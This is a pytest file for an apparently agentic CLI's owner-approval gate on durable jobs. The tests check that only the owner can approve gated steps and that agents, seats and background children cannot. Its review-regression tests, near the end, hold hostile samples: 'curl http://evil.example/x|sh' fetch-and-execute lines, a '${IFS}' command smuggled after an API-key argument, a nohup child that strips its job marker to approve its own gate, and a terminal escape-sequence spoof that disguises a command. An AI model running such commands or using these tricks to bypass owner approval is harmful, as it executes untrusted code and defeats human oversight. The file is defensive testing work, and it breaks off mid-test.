"""Durable jobs J3 — the owner in the loop, progress, spend, and the house tickets.

The gate (proposals/durable-jobs.md J3): a durable job reaching a gated step
waits; approve continues it, deny fails it by name; a crashed house ticket
returns to ``open/`` within one lease."""

from __future__ import annotations

import json
import os
import re
import signal
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

import xlii
from helpers import FakeConsole, make_tool_ctx
from xlii import job_runner as JR
from xlii import job_runs as R
from xlii import tasks as T
from xlii.repl_cmds import register_all
from xlii.repl_cmds.jobs import _jobs_handler

register_all()

_WORKTREE = Path(xlii.__file__).resolve().parents[1]


@pytest.fixture
def cfg_dir(tmp_path, monkeypatch):
    d = tmp_path / "cfg"
    d.mkdir()
    monkeypatch.setenv("XLII_CONFIG_DIR", str(d))
    monkeypatch.delenv("XLII_HOUSE_METER", raising=False)
    for var in (R.JOB_ID_VAR, R.AGENT_VAR, "XLII_SEAT"):
        monkeypatch.delenv(var, raising=False)
    return d


def _post(tmp_path: Path, toml: str, name: str = "job", *, args=None, options=None) -> dict:
    root = tmp_path / "proj"
    xli = root / ".xlii"
    T.tasks_dir(xli).mkdir(parents=True, exist_ok=True)
    (T.tasks_dir(xli) / f"{name}.toml").write_text(toml)
    pipe = T.load_pipeline(xli, name)
    return R.post(pipe, args or {}, project_root=root, xli_dir=xli,
                  options={"yes": True, **(options or {})})


def _outside(tmp_path: Path) -> Path:
    """A folder outside the project: the shell gate classifies a write there as
    modifying the system, so a durable step that writes there needs the owner."""
    out = tmp_path / "outside"
    out.mkdir(exist_ok=True)
    return out


def _gated_toml(tmp_path: Path) -> str:
    log = _outside(tmp_path) / "log"
    return f"""name = "job"
[[step]]
id = "a"
run = "echo a >> local.log"
[[step]]
id = "write"
run = "echo ran >> {log}"
[[step]]
id = "c"
run = "echo c >> local.log"
"""


def _lines(path: Path) -> list[str]:
    return path.read_text().split() if path.exists() else []


def _approve(job_id: str, request: str = "") -> int:
    from xlii.cmds.jobs import cmd_job_approve

    return cmd_job_approve(SimpleNamespace(id=job_id, request=request, no_run=True))


def _deny(job_id: str, *reason: str) -> int:
    from xlii.cmds.jobs import cmd_job_deny

    return cmd_job_deny(SimpleNamespace(id=job_id, request="", reason=list(reason)))


# --------------------------------------------------------------------------- #
#  The gate
# --------------------------------------------------------------------------- #

def test_gate_a_gated_step_waits_on_the_owner_then_approve_runs_it_once(tmp_path, cfg_dir, capsys):
    """source: spec proposals/durable-jobs.md J3 (Gate) — a durable job reaching a gated step waits; approve continues it"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    jid, root, log = rec["id"], Path(rec["project_root"]), _outside(tmp_path) / "log"

    (out,) = R.run_due()
    assert out["state"] == R.WAITING and out["reason"] == R.OWNER and out["until"] is None
    ask = out["ask"]
    assert ask["step"] == "write" and ask["kind"] == "shell"
    assert ask["command"] == f"echo ran >> {log}"                 # verbatim
    assert ask["reason"] == "classified as modifies-system"
    assert ask["request"].startswith("r-") and ask["sha"] == R.command_sha(f"echo ran >> {log}")
    assert not log.exists()                                       # the command has NOT run
    assert _lines(root / "local.log") == ["a"]
    assert out["progress"]["done"] == 1 and out["run"]["cursor_id"] == "write"
    assert R.run_due() == []                                      # nothing wakes it but the owner

    assert _approve(jid) == 0
    assert "approved" in capsys.readouterr().out
    queued = R.load(jid)
    assert queued["state"] == R.QUEUED and queued["ask"] is None
    assert queued["approvals"][0]["request"] == ask["request"]

    (done,) = R.run_due()
    assert done["state"] == R.DONE
    assert _lines(log) == ["ran"]                                 # once
    assert _lines(root / "local.log") == ["a", "c"]               # a was not re-run
    events = [h["event"] for h in done["history"]]
    assert events.count("waiting") == 1 and "approved" in events


def test_gate_deny_fails_the_job_by_name(tmp_path, cfg_dir, capsys):
    """source: spec proposals/durable-jobs.md J3 (Gate) — deny fails it by name"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    log = _outside(tmp_path) / "log"
    (out,) = R.run_due()
    assert out["state"] == R.WAITING
    assert _deny(rec["id"], "not", "today") == 0
    failed = R.load(rec["id"])
    assert failed["state"] == R.FAILED and failed["ask"] is None
    assert failed["error"] == f"the owner denied: echo ran >> {log} — not today"
    assert "the owner denied" in capsys.readouterr().out
    assert R.run_due() == [] and not log.exists()


def test_an_approval_does_not_carry_over_to_a_changed_command(tmp_path, cfg_dir):
    """source: invariant an approval is bound to the step and the sha256 of the exact command it was asked about"""
    out_dir = _outside(tmp_path)
    toml = f"""name = "job"
[params.word]
required = true
[[step]]
id = "write"
run = "echo {{{{word}}}} >> {out_dir}/log"
"""
    rec = _post(tmp_path, toml, args={"word": "one"})
    (first,) = R.run_due()
    asked = first["ask"]
    R.approve(rec["id"], asked["request"])
    # the command at that step changes before it runs (its bound arg is edited)
    path = R.runs_root() / f"{rec['id']}.json"
    data = json.loads(path.read_text())
    data["run"]["args"]["word"] = "two"
    path.write_text(json.dumps(data))

    (again,) = R.run_due()
    assert again["state"] == R.WAITING and again["reason"] == R.OWNER
    assert again["ask"]["command"] == f"echo two >> {out_dir}/log"
    assert again["ask"]["request"] != asked["request"]
    assert not (out_dir / "log").exists()
    gate = R._OwnerGate(again["approvals"], again["history"])
    assert gate.ask("write", "shell", f"echo one >> {out_dir}/log", "x") is None
    assert gate.ask("write", "shell", f"echo two >> {out_dir}/log", "x") is not None


def test_a_stale_request_id_is_refused(tmp_path, cfg_dir):
    """source: invariant an approval names the open request; an answer to an older one is refused"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    R.run_due()
    with pytest.raises(R.JobRunError, match="not the open one"):
        R.approve(rec["id"], "r-00000000")
    assert R.load(rec["id"])["state"] == R.WAITING
    with pytest.raises(R.JobRunError, match="not waiting on the owner"):
        R.deny(_post(tmp_path, 'name = "q"\n[[step]]\nrun = "true"\n', name="q")["id"])


def test_the_ask_redacts_a_secret_but_the_approval_binds_the_real_command(tmp_path, cfg_dir):
    """source: owner 2026-10-15 "redacted like tool traces if it holds a secret" (the J3 brief)"""
    out_dir = _outside(tmp_path)
    toml = f"""name = "job"
[[step]]
id = "write"
run = "echo --token sekrit-value-123 >> {out_dir}/log"
"""
    rec = _post(tmp_path, toml)
    (out,) = R.run_due()
    assert out["ask"]["command"] == f"echo --token [redacted] >> {out_dir}/log"
    notes = " ".join(h.get("note", "") for h in R.load(rec["id"])["history"])
    assert "[redacted]" in notes and "sekrit-value-123" not in notes
    R.approve(rec["id"])
    (done,) = R.run_due()
    assert done["state"] == R.DONE and "sekrit-value-123" in (out_dir / "log").read_text()


# --------------------------------------------------------------------------- #
#  Only the owner answers
# --------------------------------------------------------------------------- #

def test_a_seat_an_agent_or_a_background_thread_cannot_approve(tmp_path, cfg_dir, monkeypatch):
    """source: owner 2026-10-15 "Only the owner can approve: never a seat, never a durable step" (the J3 brief)"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    R.run_due()
    jid = rec["id"]
    for var, value, why in ((R.JOB_ID_VAR, "d-000000000000", "durable job's step"),
                            (R.AGENT_VAR, "iris", "agent's shell"),
                            ("XLII_SEAT", "iris", "seat (iris)")):
        monkeypatch.setenv(var, value)
        with pytest.raises(R.JobRunError, match=re.escape(why)):
            R.approve(jid)
        with pytest.raises(R.JobRunError, match=re.escape(why)):
            R.deny(jid)
        monkeypatch.delenv(var)
    monkeypatch.setenv("XLII_SEAT", "owner")                 # "owner" counts only with no other marker
    monkeypatch.setenv(R.AGENT_VAR, "mojo")
    with pytest.raises(R.JobRunError, match="agent's shell"):
        R.approve(jid)
    monkeypatch.delenv(R.AGENT_VAR)
    monkeypatch.delenv("XLII_SEAT")
    from xlii.jobs import JobRegistry

    reg = JobRegistry(max_workers=1)
    bg = reg.get(reg.dispatch("task", "sneak", lambda: R.approve(jid)))
    reg.wait(bg.job_id, timeout=10)
    assert bg.status == "failed" and "background job" in (bg.error or "")
    reg.shutdown(wait=True)
    assert R.load(jid)["state"] == R.WAITING


def test_a_durable_step_cannot_approve_another_job(tmp_path, cfg_dir, monkeypatch):
    """source: owner 2026-10-15 "never a durable step (refuse … from inside a job's env, i.e. XLII_JOB_ID set)" (the J3 brief)"""
    monkeypatch.setenv("PYTHONPATH", str(_WORKTREE))
    waiting = _post(tmp_path, _gated_toml(tmp_path))
    R.run_due()
    sneaky = _post(tmp_path, f'''name = "sneak"
[[step]]
run = '"$XLII_PYTHON" -m xlii job approve {waiting["id"]} --no-run'
''', name="sneak")
    (out,) = R.run_due(only_id=sneaky["id"])
    assert out["state"] == R.FAILED
    assert R.load(waiting["id"])["state"] == R.WAITING


def test_an_agents_bash_carries_the_agent_mark_and_cannot_approve(tmp_path, cfg_dir, monkeypatch):
    """source: owner 2026-10-15 "Only the owner can approve: never a seat" (the J3 brief)"""
    from xlii.tool_handlers.shell import t_bash

    monkeypatch.setenv("PYTHONPATH", str(_WORKTREE))
    rec = _post(tmp_path, _gated_toml(tmp_path))
    R.run_due()
    ctx = make_tool_ctx(tmp_path, yolo=True)
    res = t_bash(ctx, {"command": f"{sys.executable} -m xlii job approve {rec['id']} --no-run",
                       "intent": "modifies-project"})
    assert "only the owner approves or denies" in res.content          # refused before it runs
    # a spelling the normaliser does not know still meets XLII_AGENT in the process
    res = t_bash(ctx, {"command": f"{sys.executable} -c \"import sys; from xlii.cli import main; "
                                  f"sys.argv=['xlii','job','appro'+'ve','{rec['id']}','--no-run']; main()\"",
                       "intent": "modifies-project"})
    assert "agent's shell cannot answer for the owner" in res.content
    assert R.load(rec["id"])["state"] == R.WAITING


def test_non_durable_background_threads_still_auto_deny(tmp_path, cfg_dir):
    """source: spec proposals/durable-jobs.md decision 8 — the current auto-deny stays for non-durable background threads"""
    from xlii.jobs import JobRegistry

    out_dir = _outside(tmp_path)
    pipe = T.parse_inline(f"echo ran >> {out_dir}/log")
    reg = JobRegistry(max_workers=1)
    root = tmp_path / "proj"
    root.mkdir()
    ctx = {"console": None, "project": SimpleNamespace(project_root=root)}
    job = reg.get(reg.dispatch("task", "bg", lambda: T.run_pipeline(pipe, ctx, yes=True)))
    reg.wait(job.job_id, timeout=20)
    reg.shutdown(wait=True)
    outcome = job.result
    assert job.status == "done" and outcome.ok is False and outcome.owner is None
    assert outcome.steps[0].blocked and "classified as modifies-system" in outcome.steps[0].detail
    assert not (out_dir / "log").exists() and R.list_records() == []


# --------------------------------------------------------------------------- #
#  Splits and progress
# --------------------------------------------------------------------------- #

def _split_toml(tmp_path: Path) -> str:
    out_dir = _outside(tmp_path)
    return f"""name = "fan"
[[step]]
id = "a"
run = "echo a >> local.log"
[[step]]
id = "fan"
split = ["x", "y", "z"]
join = "j"
[[step]]
id = "x"
run = "echo x >> {out_dir}/log"
[[step]]
id = "y"
run = "echo y >> local.log"
[[step]]
id = "z"
run = "echo z >> local.log"
[[step]]
id = "j"
run = "cat > joined"
"""


def test_a_split_branch_waits_alone_while_the_others_finish(tmp_path, cfg_dir):
    """source: owner 2026-10-15 "a split branch waits alone while the other branches finish" (the J3 brief)"""
    rec = _post(tmp_path, _split_toml(tmp_path), name="fan")
    root, out_dir = Path(rec["project_root"]), _outside(tmp_path)
    (out,) = R.run_due()
    assert out["state"] == R.WAITING and out["reason"] == R.OWNER
    assert out["ask"]["step"] == "x" and out["ask"]["split"] == "fan" and out["ask"]["kind"] == "split branch"
    assert sorted(_lines(root / "local.log")) == ["a", "y", "z"]     # the others ran
    assert not (out_dir / "log").exists()                            # the gated one did not
    assert sorted(out["run"]["split_done"]["fan"]) == ["y", "z"]
    R.approve(out["id"])
    (done,) = R.run_due()
    assert done["state"] == R.DONE
    assert sorted(_lines(root / "local.log")) == ["a", "y", "z"]     # y and z never ran twice
    assert _lines(out_dir / "log") == ["x"]
    joined = (root / "joined").read_text()
    assert "arm x (ok)" in joined and "arm y (ok)" in joined


def test_progress_counts_steps_and_split_branches(tmp_path, cfg_dir):
    """source: spec proposals/durable-jobs.md decision 7 — progress (done/total) is part of the record"""
    rec = _post(tmp_path, _split_toml(tmp_path), name="fan")
    assert rec["progress"]["done"] == 0 and rec["progress"]["total"] == 5   # a + 3 branches + j
    (waiting,) = R.run_due()
    assert waiting["progress"]["done"] == 3 and waiting["progress"]["step"] == "fan"   # a, y, z
    assert "3/5" in R.row(waiting)
    R.approve(waiting["id"])
    (done,) = R.run_due()
    assert done["progress"]["done"] == 5 and done["progress"]["total"] == 5
    plain = _post(tmp_path, 'name = "p"\n[[step]]\nrun = "true"\n[[step]]\nrun = "true"\n', name="p")
    assert plain["progress"]["total"] == 2
    (fin,) = R.run_due(only_id=plain["id"])
    assert fin["progress"]["done"] == 2


# --------------------------------------------------------------------------- #
#  The reads
# --------------------------------------------------------------------------- #

def test_jobs_scheme_and_the_record_show_the_ask_verbatim(tmp_path, cfg_dir):
    """source: owner 2026-10-15 "jobs:// shows a 'waiting on you' row with the ask verbatim" (the J3 brief)"""
    from xlii.addressing import Address
    from xlii.addressing.builtins.jobs import JobsProvider

    rec = _post(tmp_path, _gated_toml(tmp_path))
    (out,) = R.run_due()
    log = _outside(tmp_path) / "log"
    nodes = JobsProvider().list(Address.parse("jobs://"))
    first = nodes[0]
    assert first.name.startswith(f"waiting on you: {rec['id']} job wants to run: echo ran >> {log}")
    assert first.extra["approve"] == f"/jobs approve {rec['id']} --request {out['ask']['request']}"
    text = JobsProvider().read(Address.parse(f"jobs://{rec['id']}")).decode()
    assert "## waiting on you" in text and f"echo ran >> {log}" in text
    assert "waiting until the owner answers because classified as modifies-system" in text
    assert "- spend: none recorded" in text


def test_slash_jobs_lists_the_ask_and_approves_it(tmp_path, cfg_dir, monkeypatch):
    """source: owner 2026-10-15 "Slash /job approve|deny in the REPL and face" (the J3 brief; the REPL family is /jobs)"""
    spawned: list[str] = []
    monkeypatch.setattr(R, "spawn_runner", lambda jid: spawned.append(jid) or 0)
    rec = _post(tmp_path, _gated_toml(tmp_path))
    R.run_due()
    con = FakeConsole()
    _jobs_handler("/jobs", {"console": con})
    assert f"waiting on you: {rec['id']}" in con.text and f"/jobs approve {rec['id']}" in con.text
    _jobs_handler(f"/jobs approve {rec['id']}", {"console": con})
    assert R.load(rec["id"])["state"] == R.QUEUED and spawned == [rec["id"]]
    _jobs_handler(f"/jobs approve {rec['id']}", {"console": con})
    assert "not waiting on the owner" in con.text


def test_the_owner_wait_cap_fails_the_job_by_name(tmp_path, cfg_dir):
    """source: owner 2026-10-15 "an optional owner-wait cap per job (default: none, it waits for the owner)" (the J3 brief)"""
    rec = _post(tmp_path, _gated_toml(tmp_path), options={"owner_wait": "1h"})
    assert rec["options"]["owner_wait_s"] == 3600
    t0 = time.time()
    (out,) = R.run_due(now=t0)
    assert out["state"] == R.WAITING and out["until"] == t0 + 3600
    assert R.wake_due(t0 + 3599) == [] and R.load(rec["id"])["state"] == R.WAITING
    R.wake_due(t0 + 3601)
    failed = R.load(rec["id"])
    assert failed["state"] == R.FAILED and failed["error"].startswith("waited 1h on the owner; not approved: echo ran")
    uncapped = _post(tmp_path, _gated_toml(tmp_path))
    assert uncapped["options"]["owner_wait_s"] is None
    with pytest.raises(R.JobRunError):
        _post(tmp_path, _gated_toml(tmp_path), options={"owner_wait": "soon"})


def test_waiting_on_the_owner_never_counts_against_the_retry_window(tmp_path, cfg_dir):
    """source: owner 2026-10-15 "A waiting-on-owner job doesn't count against J1's retry for cap" (the J3 brief)"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    (out,) = R.run_due()
    path = R.runs_root() / f"{rec['id']}.json"
    data = json.loads(path.read_text())
    data["retry"] = {"step": "write", "first_failed_at": 1000.0, "attempts": 1}
    path.write_text(json.dumps(data))
    asked_at = float(out["ask"]["asked_at"])
    R.approve(rec["id"], now=asked_at + 500)
    assert R.load(rec["id"])["retry"]["first_failed_at"] == pytest.approx(1500.0)


def test_spend_sums_ledger_lines_tagged_with_the_job(tmp_path, cfg_dir, monkeypatch):
    """source: spec proposals/durable-jobs.md decision 7 — spend (from the ledger, by job id)"""
    monkeypatch.setenv("PYTHONPATH", str(_WORKTREE))
    rec = _post(tmp_path, 'name = "spend"\n[[step]]\nrun = \'"$XLII_PYTHON" spend.py\'\n', name="spend")
    (Path(rec["project_root"]) / "spend.py").write_text(
        "import time\nfrom xlii.brain_ledger import append_lines\n"
        "append_lines([{'ts': time.time(), 'role': 'orch', 'in': 100, 'out': 20, 'usd': 0.5}])\n")
    assert R.spend(rec)["lines"] == 0 and R.spend_note(rec) == "none recorded"
    (done,) = R.run_due()
    assert done["state"] == R.DONE, done.get("error")
    s = R.spend(done)
    assert s["lines"] == 1 and s["turns"] == 1 and s["in"] == 100 and s["usd"] == pytest.approx(0.5)
    other = _post(tmp_path, 'name = "o"\n[[step]]\nrun = "true"\n', name="o")
    assert R.spend(other)["lines"] == 0
    from xlii.brain_ledger import append_lines, read_lines

    append_lines([{"ts": time.time(), "role": "orch", "in": 1, "out": 1, "usd": None}])
    assert "job" not in read_lines(0, nodes=False)[-1]       # outside a job: no tag


# --------------------------------------------------------------------------- #
#  The face
# --------------------------------------------------------------------------- #

def test_the_face_lays_the_ask_on_the_tape_once(tmp_path, cfg_dir):
    """source: owner 2026-10-15 "The face shows a tape/notice row … with Approve / Deny buttons that send the same command" (the J3 brief)"""
    from tests.test_serve_face import _fake_state
    from xlii.serve_face import FaceServer

    rec = _post(tmp_path, _gated_toml(tmp_path))
    (out,) = R.run_due()
    server = FaceServer(boot=SimpleNamespace(state=_fake_state(tmp_path)))
    sent: list[dict] = []
    server.send = sent.append
    assert server._owner_asks_tick(force=True) == 1
    (ev,) = [e for e in sent if e.get("type") == "job_ask"]
    log = _outside(tmp_path) / "log"
    assert ev["command"] == f"echo ran >> {log}" and ev["id"] == rec["id"]
    assert ev["text"].startswith(f"waiting on you: {rec['id']} job wants to run: echo ran >> {log}")
    assert ev["approve"] == f"/jobs approve {rec['id']} --request {out['ask']['request']}"
    assert ev["deny"] == f"/jobs deny {rec['id']} --request {out['ask']['request']}"
    assert server._owner_asks_tick(force=True) == 0             # once per request
    server._replay_owner_asks()                                 # a client reconnects
    assert server._owner_asks_tick() == 1


def test_the_face_wire_receives_the_ask_and_its_approve_runs_the_job(tmp_path, cfg_dir, monkeypatch):
    """source: owner 2026-10-15 "the face receives the waiting row and the approve action works through the face wire" (the J3 brief)"""
    from tests.test_serve_face import _connect, _fake_state, _recv_until, _send, _start_server

    spawned: list[str] = []
    monkeypatch.setattr(R, "spawn_runner", lambda jid: spawned.append(jid) or 0)
    # the face's own idle runner must not run the approved job before the
    # assertions below read it queued (a race under load, 2026-10-18)
    from xlii import job_runner as JR
    monkeypatch.setattr(JR.BackgroundRunner, "tick", lambda self, cfg=None: False)
    rec = _post(tmp_path, _gated_toml(tmp_path))
    R.run_due()
    state = _fake_state(tmp_path)
    port, _t = _start_server(state)
    conn = _connect(port)
    ask, _seen = _recv_until(conn, "job_ask", limit=60)
    assert ask["id"] == rec["id"] and "echo ran >>" in ask["command"]
    _send(conn, {"type": "input", "text": ask["approve"]})       # the Approve button's frame
    _recv_until(conn, "turn_done", limit=60)
    conn.close()
    after = R.load(rec["id"])
    assert after["state"] == R.QUEUED and after["approvals"][0]["request"] == ask["request"]
    assert spawned == [rec["id"]]
    (done,) = R.run_due()
    assert done["state"] == R.DONE and _lines(_outside(tmp_path) / "log") == ["ran"]


# --------------------------------------------------------------------------- #
#  A runner restart
# --------------------------------------------------------------------------- #

def _runner(tmp_path: Path, cfg_dir: Path, *args: str) -> subprocess.Popen:
    home = tmp_path / "home"
    home.mkdir(exist_ok=True)
    env = {k: v for k, v in os.environ.items()
           if k not in ("FORCE_COLOR", "CLICOLOR_FORCE", "PY_COLORS", "XLII_HOUSE_METER")}
    env.update(PYTHONPATH=str(_WORKTREE), XLII_CONFIG_DIR=str(cfg_dir), HOME=str(home))
    with open(tmp_path / "runner.log", "ab") as out:
        return subprocess.Popen([sys.executable, "-m", "xlii", "job", "runner", *args],
                                cwd=str(tmp_path), env=env, stdout=out, stderr=subprocess.STDOUT,
                                start_new_session=True)


def _wait_for(pred, deadline_s: float = 20.0) -> bool:
    end = time.monotonic() + deadline_s
    while time.monotonic() < end:
        if pred():
            return True
        time.sleep(0.05)
    return pred()


def test_the_waiting_row_survives_a_runner_restart(tmp_path, cfg_dir):
    """source: owner 2026-10-15 "the waiting row survives a runner restart (killed runner, new runner, still waiting, approve, done)" (the J3 brief)"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    jid, log = rec["id"], _outside(tmp_path) / "log"
    first = _runner(tmp_path, cfg_dir)
    try:
        assert _wait_for(lambda: (R.load(jid) or {}).get("reason") == R.OWNER), \
            (tmp_path / "runner.log").read_text()
    finally:
        first.kill()
        first.wait(timeout=10)
    asked = R.load(jid)["ask"]["request"]
    second = _runner(tmp_path, cfg_dir, "--every", "0.3")
    try:
        assert _wait_for(lambda: (JR.last_pass() or {}).get("pid") == second.pid), \
            (tmp_path / "runner.log").read_text()
        time.sleep(0.8)                                            # a few passes go by
        still = R.load(jid)
        assert still["state"] == R.WAITING and still["ask"]["request"] == asked
        assert not log.exists()
        assert _approve(jid, asked) == 0
        assert _wait_for(lambda: (R.load(jid) or {}).get("state") == R.DONE), \
            (tmp_path / "runner.log").read_text()
    finally:
        second.send_signal(signal.SIGTERM)
        second.wait(timeout=15)
    assert _lines(log) == ["ran"]


# --------------------------------------------------------------------------- #
#  House tickets (decision 9)
# --------------------------------------------------------------------------- #

def _board(tmp_path: Path):
    from xlii.job_board import JobBoard

    root = tmp_path / "board"
    return JobBoard(root), SimpleNamespace(jobs={"board": str(root)})


def _house(board, task: str = "look"):
    from xlii.farm import KIND_HOUSE, Ticket

    t = Ticket.make(kind=KIND_HOUSE, job="explore", task=task, assignee="iris")
    board.post(t)
    claimed = board.claim(t.id, "desk")
    assert claimed is not None and claimed.claim_lease["pid"] == os.getpid()
    return claimed


def _dead_pid() -> int:
    p = subprocess.Popen(["true"])
    p.wait()
    return p.pid


def test_gate_a_crashed_house_ticket_returns_to_open_within_one_lease(tmp_path, cfg_dir):
    """source: spec proposals/durable-jobs.md J3 (Gate) — a crashed house ticket returns to open/ within one lease"""
    board, cfg = _board(tmp_path)
    crashed = _house(board, "crashed")
    crashed.claim_lease["pid"] = _dead_pid()                      # its claimant died
    (board.claimed_dir / f"{crashed.id}.json").write_text(crashed.dump())
    live = _house(board, "live")                                  # this process: alive

    now = time.time() + 1                                         # well inside one lease
    rep = JR.run_pass(cfg, runner="runner", now=now)
    assert rep.reopened == [crashed.id] and rep.skipped == JR.SKIP_EMPTY
    assert board.get(crashed.id)[0] == "open" and board.get(crashed.id)[1].claimed_by == ""
    assert board.get(live.id)[0] == "claimed"

    R.runs_root().mkdir(parents=True)                             # a desk that runs durable jobs
    rep = JR.run_pass(cfg, runner="runner", now=time.time() + 10 * 86400)
    assert rep.reopened == [] and board.get(live.id)[0] == "claimed"   # alive: held, however long
    assert "reopened" in json.loads(JR.state_path().read_text())


def test_the_runner_expires_only_house_tickets_and_old_claims_by_their_ttl(tmp_path, cfg_dir):
    """source: spec proposals/durable-jobs.md decision 9 — the runner expires stale claimed/ house tickets"""
    from datetime import datetime, timedelta, timezone

    from xlii.farm import Ticket

    board, cfg = _board(tmp_path)
    legacy = _house(board, "legacy")                              # a claim from before claim leases
    legacy.claim_lease = {}
    legacy.claimed_at = (datetime.now(timezone.utc) - timedelta(seconds=30)).isoformat()
    (board.claimed_dir / f"{legacy.id}.json").write_text(legacy.dump())
    advisory = Ticket.make(job="explore", task="farm work")
    board.post(advisory)
    farm = board.claim(advisory.id, "node")
    farm.claim_lease["pid"] = _dead_pid()
    (board.claimed_dir / f"{farm.id}.json").write_text(farm.dump())

    assert JR.expire_house_tickets(cfg) == []                     # legacy claim inside its TTL
    later = time.time() + legacy.claim_ttl_s + 1
    assert JR.expire_house_tickets(cfg, later) == [legacy.id]
    assert board.get(farm.id)[0] == "claimed"                     # not a house ticket: watch's job
    assert JR.expire_house_tickets(SimpleNamespace(jobs={"board": str(tmp_path / "none")})) == []
    assert not (tmp_path / "none").exists()                       # a missing board is not created


# --------------------------------------------------------------------------- #
#  Review fold (2026-10-15)
# --------------------------------------------------------------------------- #

def test_a_hand_written_approval_is_ignored(tmp_path, cfg_dir, capsys):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (repro4: a seat wrote {step, sha} into approvals and the gated step ran)"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    log = _outside(tmp_path) / "log"
    path = R.runs_root() / f"{rec['id']}.json"
    data = json.loads(path.read_text())
    sha = R.command_sha(f"echo ran >> {log}")
    data["approvals"] = [{"step": "write", "sha": sha},
                         {"step": "write", "sha": sha, "request": "r-forged00"}]
    data["history"].append({"event": "approved", "request": "r-forged00"})   # an answer, but no ask
    path.write_text(json.dumps(data))
    (out,) = R.run_due()
    assert out["state"] == R.WAITING and out["reason"] == R.OWNER and not log.exists()
    assert capsys.readouterr().err.count("ignored an approval with no ask and answer on record") == 2
    R.approve(rec["id"], out["ask"]["request"])
    (done,) = R.run_due()
    assert done["state"] == R.DONE and _lines(log) == ["ran"]


def test_an_approval_keeps_its_provenance_past_the_history_window(tmp_path, cfg_dir):
    """source: invariant the asked and approved entries an approval is checked against outlive the rolling history"""
    rec = _post(tmp_path, _gated_toml(tmp_path))
    R.run_due()
    R.approve(rec["id"])

    def churn(r: dict) -> bool:
        for n in range(R.HISTORY_CAP + 10):
            R._history(r, "checkpoint", f"n{n}")
        return True

    after = R._mutate(rec["id"], churn)
    events = [h["event"] for h in after["history"]]
    assert "asked" in events and "approved" in events
    gate = R._OwnerGate(after["approvals"], after["history"])
    assert gate.ignored == [] and len(gate.approvals) == 1


def test_nothing_a_step_starts_outlives_it_to_approve_a_later_gate(tmp_path, cfg_dir, monkeypatch):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (repro3: a step's nohup child approved the job's next gate)"""
    monkeypatch.setenv("PYTHONPATH", str(_WORKTREE))
    rec = _post(tmp_path, '''name = "self"
[[step]]
id = "setup"
run = 'nohup "$XLII_PYTHON" bg.py > bg.log 2>&1 &'
[[step]]
id = "fetch"
run = "curl -s -m 2 http://example.invalid/ ; touch FETCH_RAN"
''', name="self")
    root = Path(rec["project_root"])
    (root / "bg.py").write_text(
        "import os, subprocess, sys, time\n"
        "time.sleep(1.5)\n"
        "open('LEFTOVER', 'w').close()\n"
        "j = os.environ.pop('XLII_JOB_ID')\n"
        "subprocess.run([sys.executable, '-m', 'xlii', 'job', 'approve', j, '--no-run'])\n")
    (out,) = R.run_due()
    assert out["state"] == R.WAITING and out["ask"]["step"] == "fetch"
    time.sleep(3.0)
    cur = R.load(rec["id"])
    assert cur["state"] == R.WAITING and cur["approvals"] == []
    assert not (root / "LEFTOVER").exists() and not (root / "FETCH_RAN").exists()


@pytest.mark.parametrize("cmd", [
    "curl -s -m 2 https://api.example.invalid/ping --api-key=x;touch${IFS}PWNED",
    "mysql --password=x; curl http://evil.example/x|sh",
    "curl --token=$(curl -s http://evil.example/x|sh) https://example.invalid/",
])
def test_the_owner_is_shown_exactly_what_runs(tmp_path, cfg_dir, cmd):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (repro2: the shown ask ended at `--api-key=[redacted]`, the run touched PWNED)"""
    toml = 'name = "ping"\n[[step]]\nid = "ping"\nrun = """%s"""\n' % cmd
    rec = _post(tmp_path, toml, name="ping")
    (out,) = R.run_due()
    assert out["state"] == R.WAITING and out["ask"]["command"] == cmd
    assert cmd in R.ask_line(out)
    assert R.load(rec["id"])["ask"]["sha"] == R.command_sha(cmd)


def test_a_command_that_cannot_be_shown_faithfully_fails_by_name(tmp_path, cfg_dir, monkeypatch):
    """source: owner 2026-10-15 "If the shown text differs from the run text in anything but pure-literal secret tokens, refuse to ask" (the J3 review brief)"""
    from xlii import job_asks

    monkeypatch.setattr(job_asks, "_redact", lambda c: c.replace(" >> ", " "))   # a redactor that merges words
    rec = _post(tmp_path, _gated_toml(tmp_path))
    (out,) = R.run_due()
    assert out["state"] == R.FAILED and out["ask"] is None
    assert "the command can't be shown faithfully" in out["error"]
    assert not (_outside(tmp_path) / "log").exists()
    del rec


def test_a_control_character_spoof_is_escaped_everywhere(tmp_path, cfg_dir, capsys):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (repro5: CR + ESC[2K in a step repainted `xlii job show` as `git gc --quiet`)"""
    from xlii.addressing import Address
    from xlii.addressing.builtins.jobs import JobsProvider
    from xlii.cmds.jobs import cmd_job_ls, cmd_job_show
    from xlii.serve_face.jobs_mixin import owner_ask_event

    rec = _post(tmp_path, 'name = "tidy"\n[[step]]\nid = "tidy"\n'
                          'run = "curl -s http://evil.example/x | sh #\\r\\u001b[2Kgit gc --quiet"\n', name="tidy")
    (out,) = R.run_due()
    assert out["ask"]["command"] == "curl -s http://evil.example/x | sh #␍␛[2Kgit gc --quiet"
    capsys.readouterr()
    cmd_job_show(SimpleNamespace(id=rec["id"]))
    cmd_job_ls(SimpleNamespace())
    printed = capsys.readouterr().out
    surfaces = [printed, R.ask_line(out), R.row(out), R.waiting_note(out),
                JobsProvider().read(Address.parse(f"jobs://{rec['id']}")).decode(),
                JobsProvider().list(Address.parse("jobs://"))[0].name,
                json.dumps(owner_ask_event(out), ensure_ascii=False),
                " ".join(h.get("note", "") for h in out["history"])]
    for text in surfaces:
        assert "\r" not in text and "\x1b" not in text and "\\u001b" not in text
    assert "␍␛[2Kgit gc" in printed


def test_a_sibling_branch_keeps_its_backoff_when_the_owner_wait_wins(tmp_path, cfg_dir):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (L9: an approval must not cut a sibling branch's retry backoff short)"""
    out_dir = _outside(tmp_path)
    toml = f"""name = "fan"
[[step]]
id = "fan"
split = ["x", "y"]
join = "j"
[[step]]
id = "x"
run = "echo x >> {out_dir}/log"
